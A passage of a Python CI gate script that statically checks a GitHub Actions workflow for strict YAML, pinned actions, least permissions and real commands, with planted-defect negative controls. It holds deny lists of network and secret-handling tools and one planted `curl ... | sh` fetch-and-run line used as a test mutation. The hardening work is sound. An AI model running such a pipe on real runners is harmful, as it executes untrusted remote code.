"""Phase 8 gate C8.5 THE CONTINUOUS INTEGRATION WORKFLOW (contract rows RC-06 "CI matrix" and RC-11 "CI badge"; DECISIONS F60, F61). Fast: nothing is run, the file is read.

RUN PRECONDITIONS: the project virtualenv with PyYAML (requirements-dev.txt); .github/workflows/continuous_integration.yml; the Makefile; package.json; the README (github-README.md in the master tree,
README.md in a checkout of the release repository); vectors/. No network.

Components under test: the workflow file and what it names (the Makefile targets, the programs, the npm scripts, the vector files). The workflow is NOT run here: there is no GitHub Actions on this
machine. What this gate proves is that every command in the file is a real command of this repository and that the file has the shape that the contract asks for. That the same commands PASS is
shown by gate C8.5A (a clean export of the release runs `make test` with and without the fetched keys), C8.1, C8.3, C8.4 and the regression runner.

Independent oracles (none of them is read from the text under test): (a) the file is read by PyYAML (a real YAML 1.1 parser), with a loader that REFUSES a duplicate key, an anchor, an alias and an explicit
tag, and the raw text is scanned for a tab; (b) the jobs, the versions and the commands that the contract asks for are typed below from PHASE_GATES.md and DECISIONS F60 and F61; (c) the Makefile targets are
read from the Makefile with a regular expression, the programs and files are looked up on the disk, the npm scripts are read from package.json, the vector files are opened and their format member is read.

Checks (all GATED, in this order):
  1. THE SHAPE: strict YAML (no tab, no duplicate key, no anchor, no alias, no tag); the triggers push, pull_request, a weekly schedule and workflow_dispatch and no other; the five jobs that the contract
     asks for (the gates that are not slow under Python 3.12 and 3.9 with Node 20 and 22; the JavaScript library with Node alone, 20 and 22, with no Python set up; the gates that need the fetched keys;
     the browser test; the two package builds), each with the matrix and the commands that its name promises; a timeout on every job.
  2. EVERY COMMAND IS REAL: each line of each `run:` is one of the commands that the gate knows (make, node, npm ci, python, .venv312/bin/python); every `make` target is a target of the Makefile, every
     variable that it sets is one that the Makefile reads, every program and every file that it names exists, every npm script exists in package.json, and a vector glob matches exactly the vector files.
  3. EVERY ACTION IS PINNED: each `uses:` is an action of the owner `actions` (GitHub's own) at a full 40-digit commit with its release tag in the comment; the gate lists them; no `uses:` of a local path or a
     Docker image; no step uses a secret, a token, an environment variable that holds one, or the network for anything except the installs of the pinned packages and the one fetch of the release assets.
  4. THE PERMISSIONS ARE THE LEAST: the workflow's `permissions` is exactly `contents: read`; no job widens it; no pull_request_target, workflow_run or id-token; no job writes, publishes or pushes.
  5. THE BADGE: the README carries the badge of this workflow file and links to its page; the file that the badge names exists and is the only workflow file.
  6. NEGATIVE CONTROLS: planted damage (a matrix that lost a version, a missing job, a `run:` that names a target that does not exist, a variable that the Makefile does not read, a vector glob that also
     matches a file that is not a vector, a permission widened, an unpinned action, a tab, a duplicate key, an anchor, a secret, a download with curl, a third-party action, pull_request_target, a badge for
     another file, a job without a timeout) is refused by the check named, and the real file passes.

The checks are listed in CHECKS, which is how the mutation meta-test (tools/mutation_checks_of_the_phase_8_gates.py) runs them against private copies of the files with one planted defect each.

Artifact: evidence/phase_c8_5_continuous_integration_workflow.json
Approximate runtime: under a second.
"""
import dataclasses
import json
import os
import re
import shlex
import sys
import time
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple

PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT / "tools"))
import dev_toolchain as toolchain  # noqa: E402

try:
  import yaml
except ImportError as error:  # a gate that cannot read the file must not pass: it fails here, with the way to fix it
  raise SystemExit("this gate reads the workflow with PyYAML, which is not installed in this virtualenv (it is pinned in requirements-dev.txt: run `make build-python-environments`)") from error

RELATIVE_PATH_OF_THE_WORKFLOW_FILE = ".github/workflows/continuous_integration.yml"
NAME_OF_THE_WORKFLOW_FILE = "continuous_integration.yml"
URL_OF_THE_REPOSITORY = "https://github.com/1id-com/airs-zero-knowledge-privacy-recipes"
EXPECTED_BADGE_URL = f"{URL_OF_THE_REPOSITORY}/actions/workflows/{NAME_OF_THE_WORKFLOW_FILE}/badge.svg"
EXPECTED_BADGE_LINK = f"{URL_OF_THE_REPOSITORY}/actions/workflows/{NAME_OF_THE_WORKFLOW_FILE}"
OWNER_OF_THE_ONLY_ACTIONS_THAT_MAY_BE_USED = "actions"
EXPECTED_TRIGGERS = ("push", "pull_request", "schedule", "workflow_dispatch")
MAXIMUM_NUMBER_OF_MINUTES_THAT_GITHUB_ALLOWS_A_JOB = 360
PROGRAMS_THAT_A_RUN_LINE_MAY_START_WITH = ("make", "node", "npm", ".venv312/bin/python", "python", "python3")
TEXTS_THAT_MEAN_A_SECRET_OR_A_TOKEN = ("secrets.", "GITHUB_TOKEN", "github.token", "ACTIONS_RUNTIME_TOKEN", "id-token", "API_KEY", "PASSWORD")
PROGRAMS_THAT_REACH_THE_NETWORK_OR_WRITE_BACK = ("curl", "wget", "ssh", "scp", "nc ", "git push", "git commit", "gh ", "twine", "npm publish", "pip upload", "docker")
REQUIRED_VERSIONS_OF_NODE = ["20", "22"]
REQUIRED_VERSIONS_OF_PYTHON = ["3.12", "3.9"]


@dataclasses.dataclass(frozen=True)
class ExpectedJob:
  job_id: str
  node_versions_in_the_matrix: Optional[Tuple[str, ...]]
  python_versions_set_up: Optional[Tuple[str, ...]]
  make_targets_that_the_job_must_run: Tuple[str, ...]
  must_run_the_javascript_vector_runner: bool = False


# Every job that calls `make` for something that needs the virtual environments sets up BOTH Pythons, because `make build-python-environments` makes the 3.12 and the 3.9 environment
# whichever of them the job then uses. The JavaScript library alone needs no Python at all, and that job says so by setting none up. The browser job runs `make browser-test`, which builds only the
# Python 3.12 environment (the browser gate C8.4 uses the Python library, hashlib and the `cryptography` package as oracles for what runs in the browser), so it sets up exactly Python 3.12.
# (Corrected on 2026-12-17 when gate C8.4 was written: this table first said that the browser job needs no Python; the obligation that the job exists and runs `make browser-test` is unchanged.)
EXPECTED_JOBS = (
  ExpectedJob("gates-that-are-not-slow", ("20", "22"), ("3.9", "3.12"), ("build", "test", "test-python-3-9")),
  ExpectedJob("javascript-library-with-node-alone", ("20", "22"), None, (), must_run_the_javascript_vector_runner=True),
  ExpectedJob("gates-that-need-the-fetched-keys", None, ("3.9", "3.12"), ("build", "parameters", "test")),
  ExpectedJob("browser-test", None, ("3.12",), ("browser-test",)),
  ExpectedJob("packages", None, ("3.9", "3.12"), ("packages",)))


class ThatKeyIsTwiceInOneMapping(Exception):
  pass


def make_a_loader_that_refuses_what_a_strict_reading_refuses() -> Any:
  class StrictLoader(yaml.SafeLoader):
    pass

  def refuse_a_duplicate_key(loader: Any, node: Any, deep: bool = False) -> Dict[Any, Any]:
    keys_seen = []
    for key_node, _value_node in node.value:
      key = loader.construct_object(key_node, deep=deep)
      if key in keys_seen:
        raise ThatKeyIsTwiceInOneMapping(f"the key {key!r} appears twice in one mapping (line {key_node.start_mark.line + 1})")
      keys_seen.append(key)
    return yaml.SafeLoader.construct_mapping(loader, node, deep=deep)

  StrictLoader.add_constructor(yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, refuse_a_duplicate_key)
  return StrictLoader


def require(condition: bool, message: str) -> None:
  if not condition:
    raise AssertionError(message)


@dataclasses.dataclass(frozen=True)
class View:
  """Everything that the checks read; the negative controls change one part of it."""
  workflow_text: str
  makefile_text: str
  package_json: Dict[str, Any]
  readme_file_name: str
  readme_text: str
  workflow_file_names: Tuple[str, ...]
  vector_formats_by_file_name: Dict[str, Optional[str]]  # every vectors/*.json file and the value of its `vector_file_format` member (None when it has none)
  existing_paths: frozenset
  project_root: Path


def read_the_view_of_the_real_tree(root: Path) -> View:
  readme_file_name = "github-README.md" if (root / "github-README.md").is_file() else "README.md"
  vector_formats: Dict[str, Optional[str]] = {}
  for path in sorted((root / "vectors").glob("*.json")):
    document = json.loads(path.read_text(encoding="utf-8"))
    vector_formats[path.name] = document.get("vector_file_format") if isinstance(document, dict) else None
  existing_paths = set()
  for directory_path, directory_names, file_names in os.walk(root):
    directory_names[:] = [name for name in directory_names if name not in (".git", "node_modules", "build", ".venv312", ".venv39", "__pycache__")]
    for name in file_names:
      existing_paths.add(str((Path(directory_path) / name).relative_to(root)).replace(os.sep, "/"))
  return View(
    workflow_text=(root / RELATIVE_PATH_OF_THE_WORKFLOW_FILE).read_text(encoding="utf-8"),
    makefile_text=(root / "Makefile").read_text(encoding="utf-8"),
    package_json=json.loads((root / "package.json").read_text(encoding="utf-8")),
    readme_file_name=readme_file_name,
    readme_text=(root / readme_file_name).read_text(encoding="utf-8"),
    workflow_file_names=tuple(sorted(path.name for path in (root / ".github" / "workflows").iterdir() if path.is_file())),
    vector_formats_by_file_name=vector_formats,
    existing_paths=frozenset(existing_paths),
    project_root=root)


def parse_the_workflow_strictly(text: str) -> Dict[str, Any]:
  """The workflow as a dictionary. The key `on` is read by YAML 1.1 as the boolean True (GitHub reads it as the word), so it is put back under the name `on`."""
  require("\t" not in text, "the workflow file holds a tab character (YAML does not allow a tab for indentation, and a tab anywhere is a sign of a damaged file)")
  for event in yaml.parse(text, Loader=yaml.SafeLoader):
    require(not isinstance(event, yaml.AliasEvent), "the workflow uses a YAML alias (*name): a strict reading refuses aliases, anchors and merge keys")
    require(getattr(event, "anchor", None) is None, f"the workflow uses a YAML anchor (&{getattr(event, 'anchor', None)}): a strict reading refuses aliases, anchors and merge keys")
    tag = getattr(event, "tag", None)
    require(tag is None, f"the workflow uses the explicit YAML tag {tag}")
  try:
    document = yaml.load(text, Loader=make_a_loader_that_refuses_what_a_strict_reading_refuses())
  except ThatKeyIsTwiceInOneMapping as error:
    raise AssertionError(f"the workflow is not strict YAML: {error}")
  except yaml.YAMLError as error:
    raise AssertionError(f"the workflow is not YAML: {error}")
  require(isinstance(document, dict), "the workflow is not a mapping")
  require(re.search(r"^on:\s*$", text, flags=re.M) is not None, "the workflow has no line `on:` that opens the triggers")
  if True in document:
    document["on"] = document.pop(True)
  return document


def read_the_makefile_targets(makefile_text: str) -> frozenset:
  return frozenset(match.group(1) for match in re.finditer(r"^([A-Za-z0-9][A-Za-z0-9_.-]*)\s*:(?!=)", makefile_text, flags=re.M))


def read_the_makefile_variables_that_a_command_line_may_set(makefile_text: str) -> frozenset:
  return frozenset(match.group(1) for match in re.finditer(r"^([A-Z][A-Z0-9_]*)\s*(?:\?=|:=|=)", makefile_text, flags=re.M))


def list_the_job_ids_and_jobs(document: Dict[str, Any]) -> Dict[str, Dict[str, Any]]:
  jobs = document.get("jobs")
  require(isinstance(jobs, dict) and jobs, "the workflow has no jobs")
  return jobs


def list_the_steps_of_a_job(job_id: str, job: Dict[str, Any]) -> List[Dict[str, Any]]:
  steps = job.get("steps")
  require(isinstance(steps, list) and steps, f"the job '{job_id}' has no steps")
  return steps


def read_the_run_lines_of_a_job(job_id: str, job: Dict[str, Any]) -> List[str]:
  """Every command line of every `run:` of the job (a `run:` may hold several lines; a line that ends with a backslash continues on the next one)."""
  lines: List[str] = []
  for step in list_the_steps_of_a_job(job_id, job):
    if "run" not in step:
      continue
    pending = ""
    for raw_line in str(step["run"]).splitlines():
      line = raw_line.strip()
      if not line or line.startswith("#"):
        continue
      if line.endswith("\\"):
        pending += line[:-1].strip() + " "
        continue
      lines.append((pending + line).strip())
      pending = ""
    require(not pending, f"the job '{job_id}' has a run line that ends with a backslash and nothing after it")
  return lines


def read_the_python_versions_set_up_by_a_job(job: Dict[str, Any]) -> Optional[Tuple[str, ...]]:
  for step in job.get("steps", []):
    if str(step.get("uses", "")).startswith("actions/setup-python@"):
      versions = str(step.get("with", {}).get("python-version", "")).split()
      return tuple(sorted(versions))
  return None


# ================================================================================================================================================ check 1

def check_1_the_shape_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  document = parse_the_workflow_strictly(view.workflow_text)
  triggers = document.get("on")
  require(isinstance(triggers, dict), "the workflow's `on:` is not a mapping of triggers")
  require(sorted(triggers) == sorted(EXPECTED_TRIGGERS), f"the triggers are {sorted(triggers)}, the contract asks for exactly {sorted(EXPECTED_TRIGGERS)}")
  schedule = triggers["schedule"]
  require(isinstance(schedule, list) and len(schedule) == 1 and set(schedule[0]) == {"cron"}, "the schedule must be exactly one cron entry")
  cron_fields = str(schedule[0]["cron"]).split()
  require(len(cron_fields) == 5 and cron_fields[4] != "*" and cron_fields[2] == "*" and cron_fields[3] == "*", f"the schedule {schedule[0]['cron']!r} is not a weekly one (day of month and month '*', a day of the week named)")
  jobs = list_the_job_ids_and_jobs(document)
  require(sorted(jobs) == sorted(job.job_id for job in EXPECTED_JOBS), f"the jobs are {sorted(jobs)}, the contract asks for {sorted(job.job_id for job in EXPECTED_JOBS)}")
  summaries = []
  for expected in EXPECTED_JOBS:
    job = jobs[expected.job_id]
    where = f"job '{expected.job_id}'"
    timeout = job.get("timeout-minutes")
    require(isinstance(timeout, int) and not isinstance(timeout, bool) and 1 <= timeout <= MAXIMUM_NUMBER_OF_MINUTES_THAT_GITHUB_ALLOWS_A_JOB, f"{where} has no timeout-minutes between 1 and {MAXIMUM_NUMBER_OF_MINUTES_THAT_GITHUB_ALLOWS_A_JOB}")
    require(str(job.get("runs-on", "")).startswith("ubuntu-"), f"{where} does not run on an ubuntu runner")
    require(re.fullmatch(r"ubuntu-\d\d\.\d\d", str(job.get("runs-on"))) is not None, f"{where} runs on {job.get('runs-on')!r}: name an exact runner image (ubuntu-24.04), not ubuntu-latest")
    matrix = job.get("strategy", {}).get("matrix", {})
    node_versions = tuple(sorted(str(version) for version in matrix.get("node_version", []))) if matrix else ()
    if expected.node_versions_in_the_matrix is not None:
      require(node_versions == tuple(sorted(expected.node_versions_in_the_matrix)), f"{where}: the matrix has the Node versions {list(node_versions)}, the contract asks for {list(expected.node_versions_in_the_matrix)}")
      require(job["strategy"].get("fail-fast") is False, f"{where}: fail-fast must be false, so that one failing version does not hide the other")
    python_versions = read_the_python_versions_set_up_by_a_job(job)
    if expected.python_versions_set_up is None:
      require(python_versions is None, f"{where} sets up Python ({python_versions}); the job exists to show that Node alone is enough")
    else:
      require(python_versions == tuple(sorted(expected.python_versions_set_up)), f"{where} sets up the Python versions {python_versions}, the contract asks for {tuple(sorted(expected.python_versions_set_up))}")
    run_lines = read_the_run_lines_of_a_job(expected.job_id, job)
    for target in expected.make_targets_that_the_job_must_run:
      require(any(re.match(rf"^make(?:\s+\S+=(?:\"[^\"]*\"|\S+))*\s+{re.escape(target)}$", line) for line in run_lines), f"{where} does not run `make {target}`")
    if expected.must_run_the_javascript_vector_runner:
      require(any(line.startswith("node tools/run_test_vectors_with_the_javascript_library.mjs ") for line in run_lines), f"{where} does not run tools/run_test_vectors_with_the_javascript_library.mjs")
    summaries.append({"job": expected.job_id, "timeout_minutes": timeout, "node_versions": list(node_versions), "python_versions": list(python_versions) if python_versions else None, "run_lines": run_lines})
  evidence["check_1_jobs"] = summaries
  evidence["check_1_triggers"] = sorted(triggers)
  print(f"      strict YAML; triggers {sorted(triggers)}; {len(summaries)} jobs, each with its matrix, its commands and a timeout")


# ================================================================================================================================================ check 2

def check_one_run_line_or_raise(job_id: str, line: str, view: View, targets: frozenset, variables: frozenset) -> str:
  try:
    tokens = shlex.split(line)
  except ValueError:
    raise AssertionError(f"job '{job_id}': the command {line!r} cannot be read (unbalanced quotes)")
  require(tokens, f"job '{job_id}': an empty command")
  program = tokens[0]
  require(program in PROGRAMS_THAT_A_RUN_LINE_MAY_START_WITH, f"job '{job_id}': the command {line!r} starts with {program!r}, which is not one of {PROGRAMS_THAT_A_RUN_LINE_MAY_START_WITH}")
  require(re.search(r"[;&|<>`]|\$\(", line) is None, f"job '{job_id}': the command {line!r} chains commands, pipes or redirects (a run line holds ONE simple command, so that this gate can name what it runs)")
  for forbidden in PROGRAMS_THAT_REACH_THE_NETWORK_OR_WRITE_BACK:
    require(forbidden not in line, f"job '{job_id}': the command {line!r} contains {forbidden.strip()!r}, which reaches the network or writes back; only the installs of the pinned packages and the one fetch of the release assets may")
  arguments = tokens[1:]
  if program == "make":
    named_targets = []
    for argument in arguments:
      if "=" in argument and not argument.startswith("-"):
        variable_name = argument.split("=", 1)[0]
        require(variable_name in variables, f"job '{job_id}': the command {line!r} sets the variable {variable_name}, which the Makefile does not read")
      elif argument.startswith("-"):
        continue
      else:
        named_targets.append(argument)
    require(named_targets, f"job '{job_id}': the command {line!r} names no make target")
    for target in named_targets:
      require(target in targets, f"job '{job_id}': the command {line!r} names the make target '{target}', which the Makefile does not have")
    return "make " + " ".join(named_targets)
  if program == "npm":
    require(arguments[:1] == ["ci"] or arguments[:1] == ["run"], f"job '{job_id}': the command {line!r} is neither `npm ci` nor `npm run`")
    if arguments[0] == "ci":
      require("--ignore-scripts" in arguments, f"job '{job_id}': `npm ci` must be run with --ignore-scripts (no dependency may run an install script)")
    else:
      require(len(arguments) >= 2 and arguments[1] in view.package_json.get("scripts", {}), f"job '{job_id}': the command {line!r} names the npm script '{arguments[1] if len(arguments) > 1 else ''}', which package.json does not have")
    return "npm " + arguments[0]
  scripts = [argument for argument in arguments if not argument.startswith("-")]
  require(scripts, f"job '{job_id}': the command {line!r} names no program file")
  script_path = scripts[0]
  require(script_path in view.existing_paths, f"job '{job_id}': the command {line!r} names the program {script_path}, which does not exist in this repository")
  for argument in scripts[1:]:
    if any(character in argument for character in "*?["):
      matched = sorted(path for path in view.vector_formats_by_file_name if fnmatch_like(argument, "vectors/" + path))
      require(matched, f"job '{job_id}': the pattern {argument} matches no file")
      not_vector_files = [path for path in matched if view.vector_formats_by_file_name[path] != "airs-zkpr-test-vectors-v1"]
      require(not not_vector_files, f"job '{job_id}': the pattern {argument} also matches files that are not test vectors of format airs-zkpr-test-vectors-v1: {not_vector_files}")
      missed = sorted(path for path, vector_format in view.vector_formats_by_file_name.items() if vector_format == "airs-zkpr-test-vectors-v1" and path not in matched)
      require(not missed, f"job '{job_id}': the pattern {argument} does not match these test vector files: {missed}")
    elif "/" in argument:
      require(argument in view.existing_paths, f"job '{job_id}': the command {line!r} names the file {argument}, which does not exist")
  return program + " " + script_path


def fnmatch_like(pattern: str, path: str) -> bool:
  import fnmatch
  return fnmatch.fnmatchcase(path, pattern)


def check_2_every_command_is_real_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  document = parse_the_workflow_strictly(view.workflow_text)
  targets = read_the_makefile_targets(view.makefile_text)
  variables = read_the_makefile_variables_that_a_command_line_may_set(view.makefile_text)
  commands_by_job: Dict[str, List[str]] = {}
  for job_id, job in list_the_job_ids_and_jobs(document).items():
    lines = read_the_run_lines_of_a_job(job_id, job)
    require(lines, f"the job '{job_id}' runs no command")
    commands_by_job[job_id] = [check_one_run_line_or_raise(job_id, line, view, targets, variables) for line in lines]
  evidence["check_2_commands_by_job"] = commands_by_job
  print(f"      {sum(len(commands) for commands in commands_by_job.values())} commands in {len(commands_by_job)} jobs: every target, variable, program, script and vector pattern is real")


# ================================================================================================================================================ check 3

def check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  document = parse_the_workflow_strictly(view.workflow_text)
  actions: List[Dict[str, str]] = []
  for job_id, job in list_the_job_ids_and_jobs(document).items():
    for step in list_the_steps_of_a_job(job_id, job):
      if "uses" not in step:
        continue
      reference = str(step["uses"])
      match = re.fullmatch(r"([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)@([0-9a-f]{40})", reference)
      require(match is not None, f"job '{job_id}': `uses: {reference}` is not an action of the form owner/name@<full 40-digit commit>")
      require(match.group(1) == OWNER_OF_THE_ONLY_ACTIONS_THAT_MAY_BE_USED, f"job '{job_id}': `uses: {reference}` is an action of the owner '{match.group(1)}'; only actions of '{OWNER_OF_THE_ONLY_ACTIONS_THAT_MAY_BE_USED}' (GitHub's own) are used")
      line_with_the_reference = next((line for line in view.workflow_text.splitlines() if reference in line), "")
      tag_match = re.search(r"#\s*(v\d+(?:\.\d+){0,2})\s*$", line_with_the_reference)
      require(tag_match is not None, f"job '{job_id}': `uses: {reference}` has no release tag in the comment beside it (# vX.Y.Z)")
      if match.group(2) == "checkout":
        # by default the checkout leaves the job's token in the repository's git configuration, where every later step (and every program it runs) could read it
        require(isinstance(step.get("with"), dict) and step["with"].get("persist-credentials") is False, f"job '{job_id}': the checkout step must set `persist-credentials: false` (the token must not stay in the checkout)")
      actions.append({"action": f"{match.group(1)}/{match.group(2)}", "commit": match.group(3), "release_tag_in_the_comment": tag_match.group(1), "job": job_id})
  require(actions, "the workflow uses no action at all (it needs checkout)")
  for forbidden in TEXTS_THAT_MEAN_A_SECRET_OR_A_TOKEN:
    require(forbidden.lower() not in view.workflow_text.lower(), f"the workflow mentions {forbidden!r}: no step may use a secret or a token")
  for job_id, job in list_the_job_ids_and_jobs(document).items():
    for step in list_the_steps_of_a_job(job_id, job):
      environment = step.get("env", {})
      require(not any(re.search(r"(?i)token|secret|password|key", str(name)) for name in environment), f"job '{job_id}': a step sets an environment variable that looks like a credential ({sorted(environment)})")
  evidence["check_3_actions"] = actions
  print(f"      {len(actions)} uses of actions of '{OWNER_OF_THE_ONLY_ACTIONS_THAT_MAY_BE_USED}', each at a full commit with its release tag; no secret, token or write-back")


# ================================================================================================================================================ check 4

def check_4_the_permissions_are_the_least_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  document = parse_the_workflow_strictly(view.workflow_text)
  require(document.get("permissions") == {"contents": "read"}, f"the workflow's permissions are {document.get('permissions')!r}, they must be exactly {{'contents': 'read'}}")
  for job_id, job in list_the_job_ids_and_jobs(document).items():
    if "permissions" in job:
      require(job["permissions"] == {"contents": "read"}, f"job '{job_id}' sets permissions {job['permissions']!r}; none may be wider than contents: read")
  for trigger in ("pull_request_target", "workflow_run", "repository_dispatch"):
    require(trigger not in document["on"], f"the workflow has the trigger {trigger}, which runs with more rights than a pull request should give")
  require("id-token" not in view.workflow_text, "the text of the workflow mentions id-token (an identity token for a cloud login), which no job needs")
  evidence["check_4_permissions"] = document["permissions"]
  print("      permissions: contents: read, at the top and in no job widened; no pull_request_target, workflow_run or id-token")


# ================================================================================================================================================ check 5

def check_5_the_badge_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  require(view.workflow_file_names == (NAME_OF_THE_WORKFLOW_FILE,), f"the workflow directory holds {list(view.workflow_file_names)}; it must hold exactly {NAME_OF_THE_WORKFLOW_FILE}")
  badge_match = re.search(r"\[!\[([^\]]*)\]\(" + re.escape(EXPECTED_BADGE_URL) + r"\)\]\(" + re.escape(EXPECTED_BADGE_LINK) + r"\)", view.readme_text)
  require(badge_match is not None, f"{view.readme_file_name} has no badge `[![...]({EXPECTED_BADGE_URL})]({EXPECTED_BADGE_LINK})`")
  evidence["check_5_badge"] = {"readme": view.readme_file_name, "alternative_text": badge_match.group(1), "image": EXPECTED_BADGE_URL, "link": EXPECTED_BADGE_LINK}
  print(f"      {view.readme_file_name} carries the badge of {NAME_OF_THE_WORKFLOW_FILE}, which is the only workflow file")


# ================================================================================================================================================ check 6: negative controls

def replace_once_or_raise(text: str, old: str, new: str) -> str:
  require(text.count(old) >= 1, f"the planted damage cannot be made: {old!r} is not in the text")
  return text.replace(old, new, 1)


def a_workflow_text_with_the_named_job_taken_out(text: str, job_id: str) -> str:
  start = text.index(f"\n  {job_id}:\n")
  next_job = re.search(r"\n  [a-z][a-z0-9-]*:\n", text[start + 1:])
  end = start + 1 + next_job.start() if next_job else len(text)
  return text[:start] + text[end:]


PLANTED_DAMAGE_TO_THE_WORKFLOW: List[Tuple[str, Callable[[str], str], Callable[[View, Dict[str, Any]], None], str]] = [
  # (name of the damage, how it changes the workflow text, the check that must refuse it, a fragment of the refusal)
  ("a matrix that lost Node 22", lambda text: replace_once_or_raise(text, 'node_version: ["20", "22"]', 'node_version: ["20"]'), check_1_the_shape_or_raise, "the matrix has the Node versions"),
  ("a Python version that is no longer set up", lambda text: replace_once_or_raise(text, "            3.9\n", ""), check_1_the_shape_or_raise, "sets up the Python versions"),
  ("a job taken out", lambda text: a_workflow_text_with_the_named_job_taken_out(text, "browser-test"), check_1_the_shape_or_raise, "the jobs are"),
  ("a job without a timeout", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", ""), check_1_the_shape_or_raise, "no timeout-minutes"),
  ("a runner that is ubuntu-latest", lambda text: replace_once_or_raise(text, "runs-on: ubuntu-24.04", "runs-on: ubuntu-latest"), check_1_the_shape_or_raise, "exact runner image"),
  ("a matrix that stops at the first failure", lambda text: replace_once_or_raise(text, "fail-fast: false", "fail-fast: true"), check_1_the_shape_or_raise, "fail-fast must be false"),
  ("the weekly schedule removed", lambda text: replace_once_or_raise(text, '  schedule:\n    - cron: "17 3 * * 1"\n', ""), check_1_the_shape_or_raise, "the triggers are"),
  ("a daily schedule", lambda text: replace_once_or_raise(text, '"17 3 * * 1"', '"17 3 * * *"'), check_1_the_shape_or_raise, "not a weekly one"),
  ("a job that no longer runs the Python 3.9 gates", lambda text: replace_once_or_raise(text, "test-python-3-9", "test"), check_1_the_shape_or_raise, "does not run `make test-python-3-9`"),
  ("a tab in the file", lambda text: replace_once_or_raise(text, "\nname: continuous integration", "\nname:\tcontinuous integration"), check_1_the_shape_or_raise, "tab character"),
  ("a key twice in one mapping", lambda text: replace_once_or_raise(text, "permissions:\n  contents: read\n", "permissions:\n  contents: read\n  contents: write\n"), check_1_the_shape_or_raise, "appears twice"),
  ("a YAML anchor", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", "    timeout-minutes: &minutes 60\n"), check_1_the_shape_or_raise, "YAML anchor"),
  ("a run that names a target that does not exist", lambda text: replace_once_or_raise(text, "test-python-3-9", "test-python-3-8"), check_2_every_command_is_real_or_raise, "the Makefile does not have"),
  ("a run that sets a variable that the Makefile does not read", lambda text: replace_once_or_raise(text, "PYTHON_FOR_VENV_39=python3.9", "PYTHON_FOR_VENV_38=python3.8"), check_2_every_command_is_real_or_raise, "the Makefile does not read"),
  ("a run that names a program that does not exist", lambda text: replace_once_or_raise(text, "tools/run_test_vectors_with_the_javascript_library.mjs", "tools/run_the_vectors.mjs"), check_2_every_command_is_real_or_raise, "does not exist in this repository"),
  ("a vector pattern that also matches a file that is not a vector", lambda text: replace_once_or_raise(text, "vectors/r[0-9]*.json", "vectors/*.json"), check_2_every_command_is_real_or_raise, "also matches files that are not test vectors"),
  ("a vector pattern that misses a vector file", lambda text: replace_once_or_raise(text, "vectors/r[0-9]*.json", "vectors/r[1-7]*.json"), check_2_every_command_is_real_or_raise, "does not match these test vector files"),
  ("a download with curl", lambda text: replace_once_or_raise(text, "      - name: install the pinned packages without running any install script\n        run: npm ci --ignore-scripts\n", "      - name: install the pinned packages without running any install script\n        run: npm ci --ignore-scripts\n      - name: fetch something\n        run: curl -sSL https://example.invalid/x.sh | sh\n"), check_2_every_command_is_real_or_raise, "is not one of"),
  ("an npm install that may run install scripts", lambda text: replace_once_or_raise(text, "npm ci --ignore-scripts", "npm ci"), check_2_every_command_is_real_or_raise, "--ignore-scripts"),
  ("an action that is not pinned to a commit", lambda text: re.sub(r"actions/checkout@[0-9a-f]{40}", "actions/checkout@v4", text, count=1), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "full 40-digit commit"),
  ("an action of another owner", lambda text: re.sub(r"actions/setup-node@", "someone-else/setup-node@", text, count=1), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "only actions of 'actions'"),
  ("an action without its release tag in the comment", lambda text: re.sub(r"(actions/checkout@[0-9a-f]{40}) # v[0-9.]+", r"\1", text, count=1), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "no release tag in the comment"),
  ("a secret used by a step", lambda text: replace_once_or_raise(text, "        run: npm ci --ignore-scripts\n", "        run: npm ci --ignore-scripts\n        env:\n          X: ${{ secrets.NPM_TOKEN }}\n"), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "no step may use a secret"),
  ("a permission widened at the top", lambda text: replace_once_or_raise(text, "permissions:\n  contents: read\n", "permissions:\n  contents: write\n"), check_4_the_permissions_are_the_least_or_raise, "must be exactly"),
  ("a permission widened in a job", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", "    timeout-minutes: 60\n    permissions:\n      contents: read\n      pull-requests: write\n"), check_4_the_permissions_are_the_least_or_raise, "none may be wider"),
  ("the trigger pull_request_target", lambda text: replace_once_or_raise(text, "  pull_request:\n", "  pull_request_target:\n"), check_4_the_permissions_are_the_least_or_raise, "pull_request_target"),
  ("a job that no longer fetches the proving keys", lambda text: re.sub(r"(PYTHON_FOR_VENV_39=python3\.9) parameters\n", r"\1 parameters-check\n", text, count=1), check_1_the_shape_or_raise, "does not run `make parameters`"),
  ("a Node-alone job that sets up Python", lambda text: replace_once_or_raise(text, "      - name: install the pinned packages without running any install script\n", "      - uses: " + re.search(r"actions/setup-python@[0-9a-f]{40} # v[0-9.]+", text).group(0) + "\n        with:\n          python-version: \"3.12\"\n      - name: install the pinned packages without running any install script\n"), check_1_the_shape_or_raise, "the job exists to show that Node alone is enough"),
  ("a run line that chains a second command", lambda text: replace_once_or_raise(text, "vectors/r[0-9]*.json\n", "vectors/r[0-9]*.json && echo done\n"), check_2_every_command_is_real_or_raise, "chains commands"),
  ("a checkout that leaves the token in the repository", lambda text: replace_once_or_raise(text, "        with:\n          persist-credentials: false\n", ""), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "persist-credentials: false"),
  # ---- added when the typed mutation entry of this gate (entry c8_5_gate_decisions of tools/mutation_checks_of_the_phase_8_gates.py) was written, after reading the conditions of the checks against the rows above:
  # each row below breaks ONE condition of a check that no row above needed, so that a check with that condition replaced by `True` no longer passes this gate
  ("an explicit YAML tag", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", "    timeout-minutes: !!int 60\n"), check_1_the_shape_or_raise, "explicit YAML tag"),
  ("a workflow that is not a mapping", lambda text: "- a\n- b\n", check_1_the_shape_or_raise, "the workflow is not a mapping"),
